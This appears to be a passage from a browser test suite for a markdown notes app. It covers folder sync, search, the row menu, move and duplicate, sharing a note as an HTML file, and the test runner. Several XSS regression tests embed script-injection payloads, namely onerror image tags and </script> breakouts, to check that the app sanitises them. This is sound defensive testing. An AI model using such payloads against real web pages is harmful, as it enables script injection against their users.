  const syncPanel = () => document.getElementById('sync-panel');
  const syncText  = () => document.getElementById('sync-title').textContent + ' | ' + document.getElementById('sync-sub').textContent;
  const topModal  = () => [...document.querySelectorAll('.modal-overlay')].pop();
  const closeModals = () => document.querySelectorAll('.modal-overlay').forEach(m => m.remove());

  test('sync panel: off → on (folder name, last synced) → status modal → unlink', async () => {
    resetWorkspace([], [{ id: 's1', name: 'a.md', folderId: null, htmlContent: '<p>a</p>', lastModified: 0 }]);
    assert(syncPanel().dataset.state === 'off', 'state: ' + syncPanel().dataset.state);
    assert(/Sync to a folder/.test(syncText()), syncText());
    const disk = memDir('My Notes');
    await connectSync(disk);
    assert(syncPanel().dataset.state === 'on', 'state: ' + syncPanel().dataset.state);
    assert(/My Notes/.test(syncText()) && /Synced/.test(syncText()), syncText());
    assert(getComputedStyle(document.getElementById('sync-now')).display !== 'none', 'Sync now hidden');
    onSyncPanelClick();
    const m = topModal();
    assert(m && m.id === 'sync-status-modal', 'status modal not shown');
    assert(/My Notes/.test(m.querySelector('#sync-status-folder').textContent), 'folder name missing');
    m.querySelector('#sync-status-unlink').click();
    assert(!_syncActive && !_syncHandle, 'still linked after Unlink');
    assert(syncPanel().dataset.state === 'off', 'state after unlink: ' + syncPanel().dataset.state);
    assert(diskGet(disk, 'a.md') === 'a', 'unlinking touched the disk');
    closeModals();
  });

  test('sync button: top bar pill reads Sync, then "Synced … ago", then Reconnect', async () => {
    resetWorkspace([], [{ id: 's1', name: 'a.md', folderId: null, htmlContent: '<p>a</p>', lastModified: 0 }]);
    const btn = document.getElementById('btn-sync'), label = () => document.getElementById('sync-label').textContent;
    assert(getComputedStyle(btn).display !== 'none', 'top bar sync button hidden');
    assert(label() === 'Sync', 'label: ' + label());
    await connectSync(memDir());
    assert(/^Synced .*(ago|now)$/.test(label()), 'label: ' + label());
    _lastSyncTime = Date.now() - 125000; _updateSyncAge();
    assert(label() === 'Synced 2m ago', 'label: ' + label());
    _syncActive = false; updateSyncButton();
    assert(label() === 'Reconnect', 'label: ' + label());
    disconnectSync();
    assert(label() === 'Sync', 'label after unlink: ' + label());
  });

  test('sync panel: "Sync now" writes every note to the folder', async () => {
    resetWorkspace([], [{ id: 's1', name: 'a.md', folderId: null, htmlContent: '<p>a</p>', lastModified: 0 }]);
    const disk = memDir();
    await connectSync(disk);
    disk.kids.delete('a.md');                    // gone from disk, e.g. deleted by hand
    document.getElementById('sync-now').click();
    await syncSettled();
    assert(diskGet(disk, 'a.md') === 'a', 'a.md not rewritten: ' + diskList(disk));
    disconnectSync();
  });

  test('sync panel: lost permission shows Paused, Reconnect re-links the same folder', async () => {
    resetWorkspace([], [{ id: 's1', name: 'a.md', folderId: null, htmlContent: '<p>a</p>', lastModified: 0 }]);
    const disk = memDir('Work');
    let asked = 0;
    disk.requestPermission = async () => { asked++; return 'granted'; };
    await connectSync(disk);
    _syncActive = false; updateSyncButton();     // = browser revoked access
    assert(syncPanel().dataset.state === 'paused', 'state: ' + syncPanel().dataset.state);
    assert(/Paused/.test(syncText()), syncText());
    document.getElementById('sync-now').click();   // labelled "Reconnect" here
    await waitFor(() => _syncActive);
    assert(asked === 1 && _syncHandle === disk, 'did not ask for the same folder');
    assert(syncPanel().dataset.state === 'on', 'state: ' + syncPanel().dataset.state);
    assert(!document.querySelector('.modal-overlay'), 'picker modal shown although permission was granted');
    disconnectSync();
  });

  test('sync panel: without folder access (Safari/Firefox) offers a zip backup', async () => {
    resetWorkspace();
    const real = window._syncSupported;
    window._syncSupported = () => false;           // = no showDirectoryPicker
    try {
      renderSyncPanel();
      assert(syncPanel().dataset.state === 'unsupported', 'state: ' + syncPanel().dataset.state);
      assert(/Chrome/.test(syncText()) && /zip/.test(syncText()), syncText());
      onSyncPanelClick();
      const m = topModal();
      assert(m && /isn't available/.test(m.textContent), 'fallback modal not shown');
      const zip = m.querySelector('#sync-unsup-zip');
      assert(zip && /zip/i.test(zip.textContent), 'no zip export button');
    } finally {
      window._syncSupported = real;
      closeModals();
      renderSyncPanel();
    }
  });

  // ═════════════════════════════════════════════════════════════════════════
  // SEARCH ACROSS NOTES (drawer box + Ctrl/Cmd+K)
  // ═════════════════════════════════════════════════════════════════════════
  const searchBox = () => document.getElementById('search-input');
  const key = (el, k, mods = {}) => el.dispatchEvent(new KeyboardEvent('keydown', { key: k, bubbles: true, cancelable: true, ...mods }));
  const addNote = (name, md, extra = {}) => {          // a closed note, not opened in a tab
    const f = { id: 'srch' + (++seq), name, folderId: null, htmlContent: mdToHtml(md), lastModified: 0, ...extra };
    S.files.push(f); return f;
  };
  const typeSearch = q => { searchBox().value = q; renderSearch(); };
  const selected = () => { const r = quill.getSelection(); return r && quill.getText(r.index, r.length); };

  test('search: finds text in closed notes and in note names, names ranked first', () => {
    const body = addNote('notes.md', '# Trip\n\nWe saw a quokkaxyz on the island.');
    const named = addNote('quokkaxyz-facts.md', 'nothing here');
    addNote('other.md', 'unrelated');
    const r = searchNotes('QUOKKAXYZ');
    assert(r.length === 2, 'expected 2 results, got ' + r.length);
    assert(r[0].file === named && r[0].nameHit, 'name match should rank first');
    assert(r[1].file === body && r[1].count === 1, 'body match missing');
    assert(r[1].hits[0].match.toLowerCase() === 'quokkaxyz' && r[1].hits[0].before.includes('saw a'), 'bad snippet: ' + JSON.stringify(r[1].hits[0]));
  });

  test('search: finds unsaved edits in the open note without bumping lastModified', async () => {
    const f = openStored('<p>start</p>');
    quill.insertText(quill.getLength() - 1, ' wombatqq', 'user');
    f.lastModified = 123;
    const r = searchNotes('wombatqq');
    assert(r.length === 1 && r[0].file === f, 'open-note edit not found');
    assert(f.lastModified === 123, 'search changed lastModified');
  });

  test('search: notes imported but not yet opened (lazy markdown) are searchable', () => {
    const f = addNote('lazy.md', '', { _srcMd: 'deep inside: platypusqq' });
    const r = searchNotes('platypusqq');
    assert(r.length === 1 && r[0].file === f, 'lazy note not found');
    assert(f._srcMd !== undefined, 'search should not force markdown conversion');
  });

  test('search: Ctrl+K and Cmd+K open the drawer and focus the search box', async () => {
    openStored('<p>x</p>');
    closeDrawer(); quill.focus();
    key(quill.root, 'k', { ctrlKey: true });
    assert(S.drawerOpen, 'Ctrl+K did not open drawer');
    assert(document.activeElement === searchBox(), 'Ctrl+K did not focus search box');
    closeDrawer(); quill.focus();
    key(quill.root, 'k', { metaKey: true });
    assert(S.drawerOpen && document.activeElement === searchBox(), 'Cmd+K did not open search');
  });

  test('search: Enter on a hit opens that note and selects the right occurrence', async () => {
    const f = addNote('jump.md', 'first echidnazz here\n\nsecond Echidnazz there\n\nthird echidnazz');
    typeSearch('echidnazz');
    const rows = Array.from(document.querySelectorAll('#search-results .search-hit'));
    assert(rows.length === 3, 'expected 3 hit rows, got ' + rows.length);
    key(searchBox(), 'ArrowDown');                     // header → 1st hit
    key(searchBox(), 'ArrowDown');                     // → 2nd hit
    key(searchBox(), 'Enter');
    await wait(50);
    assert(S.activeTab === f.id, 'Enter did not open the note');
    const sel = quill.getSelection();
    assert(selected() === 'Echidnazz', 'selection is ' + JSON.stringify(selected()));
    assert(quill.getText(0, sel.index).includes('second'), 'jumped to the wrong occurrence');
  });

  test('search: clicking a hit jumps to it', async () => {
    const f = addNote('click.md', 'alpha\n\nbeta numbatqq gamma');
    typeSearch('numbatqq');
    document.querySelector('#search-results .search-hit').click();
    await wait(50);
    assert(S.activeTab === f.id && selected() === 'numbatqq', 'click did not jump to match');
  });

  test('search: no matches message, Esc clears, tree comes back', () => {
    openSearch();
    typeSearch('zzz-nothing-matches-zzz');
    assert(document.getElementById('drawer').classList.contains('searching'), 'results not shown');
    assert(document.querySelector('#search-results .search-empty'), 'no "No matches" message');
    key(searchBox(), 'Escape');
    assert(searchBox().value === '', 'Esc did not clear the query');
    assert(S.drawerOpen, 'first Esc should not close the drawer');
    assert(!document.getElementById('drawer').classList.contains('searching'), 'tree not restored');
  });

  test('xss: note names and text render as plain text in search results', async () => {
    addNote(`<img src=x onerror="top.__pwned.push('S20')">kiwiqq.md`, '');
    addNote('safe.md', `\`<img src=x onerror="top.__pwned.push('S21')">\` kiwiqq`);
    typeSearch('kiwiqq');
    await wait(300);
    assert(!document.querySelector('#search-results img'), 'markup rendered in results');
    notExecuted('S20'); notExecuted('S21');
    clearSearch();
  });

  // ═════════════════════════════════════════════════════════════════════════
  // ROW MENU — "⋯" / right-click / long press, Move to…, Duplicate, phone drawer
  // ═════════════════════════════════════════════════════════════════════════
  const menuWorkspace = () => resetWorkspace(
    [{ id: 'mf1', name: 'Work', parentId: null, collapsed: false },
     { id: 'mf2', name: 'Deep', parentId: 'mf1', collapsed: true },
     { id: 'mf3', name: 'Ideas', parentId: null, collapsed: false }],
    [{ id: 'ma', name: 'plan.md', folderId: 'mf1', htmlContent: '<p>plan body</p>', lastModified: 1 },
     { id: 'mb', name: 'todo.md', folderId: null, htmlContent: '<p>todo</p>', lastModified: 2 }]);
  const rowFor = name => [...document.querySelectorAll('#file-tree .tree-row')].find(r => r.querySelector('.row-name').textContent === name);
  const menuLabels = () => [...document.querySelectorAll('.row-menu .row-menu-item')].map(b => b.textContent);

  test('row menu: "⋯" opens the file and folder menus, Esc closes', () => {
    menuWorkspace(); renderTree();
    rowFor('plan.md').querySelector('.row-more').click();
    assert(menuLabels().join() === 'Open,Rename…,Move to…,Duplicate,Share as HTML file,Delete', 'file menu: ' + menuLabels());
    rowFor('Work').querySelector('.row-more').click();
    assert(document.querySelectorAll('.row-menu').length === 1, 'two menus open');
    assert(menuLabels().join() === 'New note here,New folder here,Rename…,Move to…,Delete', 'folder menu: ' + menuLabels());
    const drawerWas = S.drawerOpen;
    document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
    assert(!document.querySelector('.row-menu'), 'Esc did not close the menu');
    assert(S.drawerOpen === drawerWas, 'Esc on the menu also toggled the drawer');
  });

  test('row menu: right-click opens it; a long press opens it without opening the note', async () => {
    menuWorkspace(); renderTree();
    rowFor('todo.md').dispatchEvent(new MouseEvent('contextmenu', { bubbles: true, cancelable: true, clientX: 40, clientY: 40 }));
    assert(document.querySelector('.row-menu')?.dataset.id === 'mb', 'right-click menu missing');
    closeRowMenu();
    // If the menu closes early, report what closed it
    const closedBy = [], realClose = window.closeRowMenu;
    window.closeRowMenu = () => { closedBy.push((new Error().stack || '').split('\n').slice(2, 4).join(' < ').trim()); realClose(); };
    const realScroll = [];
    const logScroll = e => realScroll.push(e.target.id || e.target.className || e.target.nodeName);
    document.addEventListener('scroll', logScroll, true);
    try {
    const row = rowFor('todo.md');
    row.dispatchEvent(new PointerEvent('pointerdown', { bubbles: true, pointerType: 'touch', clientX: 30, clientY: 30 }));
    await wait(LONG_PRESS_MS + 150);
    assert(document.querySelector('.row-menu')?.dataset.id === 'mb', 'long press did not open the menu; closed by: ' + closedBy.join(' | ') + '; scrolls: ' + realScroll.join());
    row.dispatchEvent(new PointerEvent('pointerup', { bubbles: true, pointerType: 'touch' }));
    row.click();                                         // the click a finger release produces
    assert(document.querySelector('.row-menu')?.dataset.id === 'mb', 'the finger release closed the menu; closed by: ' + closedBy.join(' | '));
    } finally { window.closeRowMenu = realClose; document.removeEventListener('scroll', logScroll, true); }
    assert(S.activeTab !== 'mb', 'long press also opened the note');
    closeRowMenu();
    rowFor('todo.md').click();                           // the next plain tap opens it again
    assert(S.activeTab === 'mb', 'tap after long press did not open the note');
  });

  test('row menu: a short touch is a tap, not a long press', async () => {
    menuWorkspace(); renderTree();
    const row = rowFor('todo.md');
    row.dispatchEvent(new PointerEvent('pointerdown', { bubbles: true, pointerType: 'touch', clientX: 30, clientY: 30 }));
    await wait(100);
    row.dispatchEvent(new PointerEvent('pointerup', { bubbles: true, pointerType: 'touch' }));
    row.click();
    await wait(LONG_PRESS_MS);
    assert(!document.querySelector('.row-menu'), 'menu opened after a short tap');
    assert(S.activeTab === 'mb', 'tap did not open the note');
  });

  test('xss: note and folder names render as text in the row menu and Move dialog', () => {
    menuWorkspace();
    getFile('mb').name = `<img src=x onerror="top.__pwned.push('M1')">.md`;
    getFolder('mf3').name = `<img src=x onerror="top.__pwned.push('M2')">`;
    renderTree();
    openRowMenu('file', 'mb', { x: 10, y: 10 });
    assert(!document.querySelector('.row-menu img'), 'name became markup in the menu');
    closeRowMenu();
    promptMove('file', 'mb');
    assert(!document.querySelector('.move-list img'), 'name became markup in Move to…');
    document.querySelector('.modal-overlay').click();
    notExecuted('M1'); notExecuted('M2');
  });

  test('move to: notes and folders move; a folder cannot go into itself or a subfolder', () => {
    menuWorkspace(); renderTree();
    assert(moveTo('file', 'ma', 'mf2') && getFile('ma').folderId === 'mf2', 'note not moved');
    assert(!getFolder('mf2').collapsed, 'target folder not expanded');
    assert(moveTo('file', 'ma', null) && getFile('ma').folderId === null, 'note not moved to top level');
    assert(!moveTo('folder', 'mf1', 'mf2') && getFolder('mf1').parentId === null, 'folder moved into its own subfolder');
    assert(!moveTo('folder', 'mf1', 'mf1'), 'folder moved into itself');
    assert(moveTo('folder', 'mf1', 'mf3') && getFolder('mf1').parentId === 'mf3', 'folder not moved');
    assert(getFolder('mf2').parentId === 'mf1', 'subfolder did not come along');
  });

  test('move to: the dialog lists valid targets and moves on click', () => {
    menuWorkspace(); renderTree();
    promptMove('folder', 'mf1');
    const items = [...document.querySelectorAll('.move-item')].map(b => b.querySelector('.move-name').textContent);
    assert(items.join() === 'Top level,Ideas', 'targets: ' + items);
    assert(document.querySelector('.move-item.current')?.dataset.folder === '', 'current place not marked');
    [...document.querySelectorAll('.move-item')].find(b => b.textContent.includes('Ideas')).click();
    assert(!document.querySelector('.modal-overlay'), 'dialog left open');
    assert(getFolder('mf1').parentId === 'mf3', 'not moved');
  });

  test('move to: with folder sync on, the note moves on disk', async () => {
    menuWorkspace();
    const disk = memDir();
    await connectSync(disk);
    moveTo('file', 'ma', 'mf3');
    await syncSettled();
    sameList(diskList(disk), ['Ideas/', 'Ideas/plan.md', 'todo.md']);
    disconnectSync();
  });

  test('duplicate: copies the content next to the original and opens the copy', async () => {
    menuWorkspace(); renderTree();
    openFile('ma'); quill.insertText(0, 'unsaved ', 'user');
    const c1 = duplicateFile('ma'), c2 = duplicateFile('ma');
    assert(c1.name === 'plan copy.md' && c2.name === 'plan copy 2.md', 'names: ' + c1.name + ', ' + c2.name);
    assert(c1.folderId === 'mf1' && getFile(c1.id).htmlContent.includes('unsaved plan body'), 'copy missed the open edits');
    assert(S.activeTab === c2.id, 'copy not opened');
    assert(S.files.map(f => f.id).indexOf(c2.id) === S.files.map(f => f.id).indexOf('ma') + 1, 'copy not placed after the original');
  });

  test('phone: tapping a note in the tree closes the drawer', () => {
    menuWorkspace(); renderTree();
    const realPhone = window.isPhoneLayout;
    try {
      window.isPhoneLayout = () => true;
      openDrawer();
      rowFor('todo.md').click();
      assert(S.activeTab === 'mb' && !S.drawerOpen, 'drawer still open on phone');
      window.isPhoneLayout = () => false;
      openDrawer(); renderTree();
      rowFor('plan.md').click();
      assert(S.activeTab === 'ma' && S.drawerOpen, 'drawer closed on desktop');
    } finally { window.isPhoneLayout = realPhone; }
  });

  test('rename dialog says Rename, not Create', () => {
    menuWorkspace();
    promptRenameFile('mb');
    const label = document.getElementById('_mo').textContent;
    document.getElementById('_mc').click();
    assert(label === 'Rename', 'button: ' + label);
  });

  // ═════════════════════════════════════════════════════════════════════════
  // SHARE AS HTML FILE — runs from file://, so assets come from an in-memory stand-in
  // ═════════════════════════════════════════════════════════════════════════
  const shareAssets = path => {
    if (path.endsWith('fonts.css')) return `@font-face { font-family: 'X'; font-weight: 400; src: url(x.woff2) format('woff2'); }
@font-face { font-family: 'X'; font-weight: 700; src: url(x.woff2) format('woff2'); }`;
    if (path.endsWith('.css')) return '.ql-editor { color: red }';
    if (path.endsWith('.js')) return `window.__shareLib = "</script><script>top.__pwned.push('share-lib')<\/script>";`;
    return new Uint8Array([60, 115, 118, 103, 62]);   // icon / font bytes
  };
  const shareLoad = (path, binary) => Promise.resolve(shareAssets(path)).then(v =>
    binary ? (v instanceof Uint8Array ? v : new TextEncoder().encode(v)) : (typeof v === 'string' ? v : new TextDecoder().decode(v)));
  const parseShare = html => new DOMParser().parseFromString(html, 'text/html');
  const sharedNote = doc => JSON.parse(doc.getElementById('shared-note').textContent);

  test('share: HTML file inlines every library, stylesheet, font and icon', async () => {
    const html = await buildShareHtml({ id: 'sh1', name: 'Plan.md', htmlContent: '<h1>Plan</h1><p><strong>go</strong></p>' }, shareLoad);
    assert(html.startsWith('<!DOCTYPE html>'), 'no doctype');
    const doc = parseShare(html);
    assert(!doc.querySelector('script[src], link[rel="stylesheet"], link[rel="manifest"], link[rel="apple-touch-icon"]'), 'external reference left');
    assert(/^data:image\/svg\+xml;base64,/.test(doc.querySelector('link[rel="icon"]').getAttribute('href')), 'icon not inlined');
    const csp = doc.querySelector('meta[http-equiv="Content-Security-Policy"]').getAttribute('content');
    assert(csp.includes("font-src 'self' data:") && csp.includes("object-src 'none'") && csp.includes("connect-src 'self'"), 'CSP: ' + csp);
    const css = [...doc.querySelectorAll('style')].map(s => s.textContent).join('\n');
    assert((css.match(/url\(data:font\/woff2;base64,/g) || []).length === 1 && /font-weight: 400 700;/.test(css), 'font rules not merged: ' + css.slice(0, 300));
    assert(doc.querySelectorAll('script').length === 7, 'scripts: ' + doc.querySelectorAll('script').length);   // 5 libs + app + note
    const note = sharedNote(doc);
    assert(note.name === 'Plan.md' && note.md === '# Plan\n\n**go**', 'note: ' + JSON.stringify(note));
  });

  test('xss: "</script>" in a shared note or library stays inside its element', async () => {
    const md = 'a </script><script>top.__pwned.push("share-note")</script> <!-- <script> b';
    const html = await buildShareHtml({ id: 'sh2', name: '</script>.md', htmlContent: '', _srcMd: md }, shareLoad);
    const doc = parseShare(html);
    assert(doc.querySelectorAll('script').length === 7, 'note or library broke out of its <script>');
    assert(!/<\/script/i.test(doc.getElementById('shared-note').textContent), 'raw </script in note JSON');
    const note = sharedNote(doc);
    assert(note.md === md && note.name === '</script>.md', 'note changed: ' + JSON.stringify(note));
  });

  test('studio look: on by default, shared copies get it too', async () => {
    assert(document.documentElement.getAttribute('data-look') === 'studio', 'data-look is not studio');
    assert(applyStudioLook() === true, 'applyStudioLook() did not turn on');
    assert(!/data-look/.test(APP_SOURCE_HTML.match(/<html[^>]*>/i)[0]), 'APP_SOURCE_HTML captured after the look was applied');
    assert(/look'\) === 'classic'/.test(APP_SOURCE_HTML), 'shared copy lost the ?look=classic switch');
  });

  test('share: a shared copy opens its note on start (sanitised)', async () => {
    S.files = []; S.folders = []; S.openTabs = []; S.activeTab = null;
    const el = Object.assign(document.createElement('script'), { type: 'application/json', id: 'shared-note' });
    el.textContent = JSON.stringify({ v: 1, name: 'From Cihan.md', md: '# Hi\n\n<img src=x onerror="top.__pwned.push(\'share-open\')">\n\n<script>top.__pwned.push("share-open")</script>' });
    document.head.appendChild(el);
    try {
      const f = loadSharedNote();
      await wait(100);
      assert(f && S.activeTab === f.id && S.files.length === 1 && f.name === 'From Cihan.md', 'note not opened');
      assert(/<h1>Hi<\/h1>/.test(editorHtml()), 'content: ' + editorHtml());
      notExecuted('share-open');
      el.textContent = '{"md": 5}';
      assert(loadSharedNote() === null && S.files.length === 1, 'bad payload accepted');
    } finally { el.remove(); }
  });

  test('share: row menu item downloads "<name>.html"; a failed build alerts', async () => {
    const f = openMd('# Shared');
    assert(rowMenuItems('file', f.id).some(it => it?.label === 'Share as HTML file'), 'menu item missing');
    const realDl = window.dl, realFetch = window.fetchAsset;
    try {
      window.fetchAsset = shareLoad;
      let got;
      window.dl = (name, blob) => { got = { name, blob }; };
      const html = await shareFile(f.id);
      assert(got?.name === f.name.replace(/\.md$/, '.html') && got.blob.type === 'text/html' && html.includes('id="shared-note"'), 'download: ' + got?.name);
      window.fetchAsset = () => Promise.reject(new Error('offline'));
      alerts.length = 0; got = null;
      assert(await shareFile(f.id) === null && !got && alerts.length === 1, 'failure not reported');
    } finally { window.dl = realDl; window.fetchAsset = realFetch; alerts.length = 0; }
    assert(shareFileName('a/b:c.md') === 'a_b_c.html' && shareFileName('.md') === 'note.html', 'file name');
  });

  test('no uncaught errors during the run', () => assert(errors.length === 0, errors.join(' | ')));

  // Capture the zip exportWorkspace() would download, without triggering a download.
  // Returned as bytes, not a Blob (see asUpload).
  async function captureExport() {
    const realDl = window.dl, realGen = JSZip.prototype.generateAsync;
    try {
      JSZip.prototype.generateAsync = function (opts) { return realGen.call(this, { ...opts, type: 'uint8array' }); };
      return await new Promise(res => { window.dl = (_name, bytes) => res(bytes); exportWorkspace(); });
    } finally { window.dl = realDl; JSZip.prototype.generateAsync = realGen; }
  }

  // ── Runner ───────────────────────────────────────────────────────────────
  async function run() {
    const lines = [];
    // Only require libraries the page under test actually includes (older versions lack DOMPurify)
    const libs  = { Quill: 'quill', marked: 'marked', TurndownService: 'turndown', JSZip: 'jszip', DOMPurify: 'dompurify' };
    const deps  = Object.entries(libs)
      .filter(([global, src]) => document.querySelector(`script[src*="/${src}/"]`) && typeof window[global] === 'undefined')
      .map(([global]) => global);
    if (deps.length) return report([`RESULT: ERROR — dependencies failed to load (${deps.join(', ')}). Offline?`]);

    await wait(300);
    if (!S.splitOpen) toggleSplit();
    let pass = 0, fail = 0, xfail = 0, xpass = 0;
    for (const t of tests) {
      let err = null;
      try {
        await Promise.race([t.fn(), wait(8000).then(() => { throw new Error('timeout'); })]);
      } catch (e) { err = e; }
      if (t.known) {
        if (err) { xfail++; lines.push(`XFAIL ${t.name}  (known: ${t.known})`); }
        else     { xpass++; lines.push(`XPASS ${t.name}  (now passes — remove the "known" flag)`); }
      } else if (err) { fail++; lines.push(`FAIL  ${t.name}\n      ${err.message}`); }
      else            { pass++; lines.push(`PASS  ${t.name}`); }
    }
    lines.push('', `RESULT: ${pass} passed, ${fail} failed, ${xfail} known failures` + (xpass ? `, ${xpass} unexpectedly passed` : ''));
    report(lines);
  }
  function report(lines) {
    const pre = document.createElement('pre');
    pre.id = 'TEST-RESULTS';
    pre.textContent = lines.join('\n');
    document.body.appendChild(pre);
  }
  run().catch(e => report(['RESULT: ERROR — runner crashed: ' + e.stack]));
})();
